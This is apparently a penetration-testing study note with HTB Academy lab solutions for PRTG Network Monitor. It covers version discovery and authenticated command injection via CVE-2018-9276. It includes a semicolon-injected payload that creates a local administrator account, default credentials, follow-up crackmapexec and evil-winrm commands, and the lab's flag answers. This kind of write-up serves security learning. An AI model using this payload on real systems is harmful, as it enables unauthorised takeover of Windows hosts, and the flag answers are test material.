---
tags:
  - cpts
  - penetration-testing
  - prtg
  - command-injection
  - windows
date: "2026-08-14"
status: complete
difficulty: medium
---

# ⚔️ PRTG Network Monitor Attacks

> [!ABSTRACT] Objective
> Exploit PRTG Network Monitor's command injection vulnerability (CVE-2018-9276) for authenticated remote code execution through notification system abuse.

> [!INFO] Overview
> PRTG Network Monitor is an agentless network monitoring software running on Windows. 
> **Common ports:** `80`, `443`, `8080`. 
> Vulnerable versions **< 18.2.39** suffer from authenticated command injection in notification parameters.

---

## 🧪 HTB Academy Lab Solutions

> [!SUCCESS] Lab 1: Version Discovery
> **Question:** "What version of PRTG is running on the target?"
> 
> **Methodology:**
> ```bash
> # Nmap service detection
> nmap -A -Pn STMIP
> 
> # Result shows:
> # 8080/tcp open  http  Indy httpd 18.1.37.13946 (Paessler PRTG bandwidth monitor)
> # |_http-server-header: PRTG/18.1.37.13946
> ```
> **HTB Answer:** `18.1.37.13946`

> [!SUCCESS] Lab 2: RCE via Command Injection
> **Question:** "Attack the PRTG target and gain remote code execution. Submit the contents of the flag.txt file on the administrator Desktop."

> [!EXAMPLE] Step 1: Access PRTG Interface
> ```bash
> # Navigate to: https://STMIP:8080
> # Login: prtgadmin:Password123 (or default prtgadmin:prtgadmin)
> ```

> [!CHECK] Step 2: Create Malicious Notification
> 1. Navigate to **Setup** → **Account Settings** → **Notifications**
> 2. Click **Add new notification** (name it anything, e.g., `pwn`)
> 3. Scroll down and enable **"Execute Program"**
> 4. **Program File:** Select `Demo exe notification - outfile.ps1` from the dropdown.
> 5. **Parameter:** Inject the payload.
> 
> ```powershell
> test.txt;net user prtgadm1 Pwn3d_by_PRTG! /add;net localgroup administrators prtgadm1 /add
> ```
> 6. Click **Save**.

> [!CAUTION] The Semicolon Injection Trick
> PRTG passes the "Parameter" field directly into a PowerShell script without sanitization. By using a semicolon (`;`), you break out of the script's intended arguments and inject raw Windows commands. 
> *Format:* `[dummy_argument]; [malicious_command_1]; [malicious_command_2]`

> [!ATTENTION] Step 3: Execute Command Injection (Blind Execution)
> - Click the **Test** button next to your new notification to trigger it immediately.
> - **Note:** This is a *blind* command execution. You will not get direct output in the web UI. The UI will just say "EXE notification is queued up".
> - Wait 10-20 seconds for the background task to execute.

> [!EXAMPLE] Step 4: Verify Access
> ```bash
> # Test new admin user via SMB
> sudo crackmapexec smb STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'
> # Expected: [+] STMIP:445 - Pwn3d! (confirms admin access)
> ```

> [!EXAMPLE] Step 5: Remote Access & Flag Retrieval
> ```bash
> # Connect via Evil-WinRM
> evil-winrm -i STMIP -u prtgadm1 -p 'Pwn3d_by_PRTG!'
> 
> # Read flag
> type C:\Users\Administrator\Desktop\flag.txt
> ```
> **HTB Answer:** `WhOs3_m0nit0ring_wH0?`

---

## 📋 Attack Summary

> [!BUG] Vulnerability Details: CVE-2018-9276
> - **Type:** Authenticated Command Injection
> - **Method:** Notification parameter injection → PowerShell execution
> - **Requirements:** Valid PRTG credentials (Admin or user with notification rights)
> - **Impact:** Full system compromise with administrative privileges (PRTG runs as `NT AUTHORITY\SYSTEM`)

> [!TLDR] Key Takeaway
> PRTG's notification system directly passes parameters to PowerShell without sanitization. By using a semicolon (`;`) in the parameter field, you can chain arbitrary Windows commands, instantly escalating from a web admin to a SYSTEM-level shell.

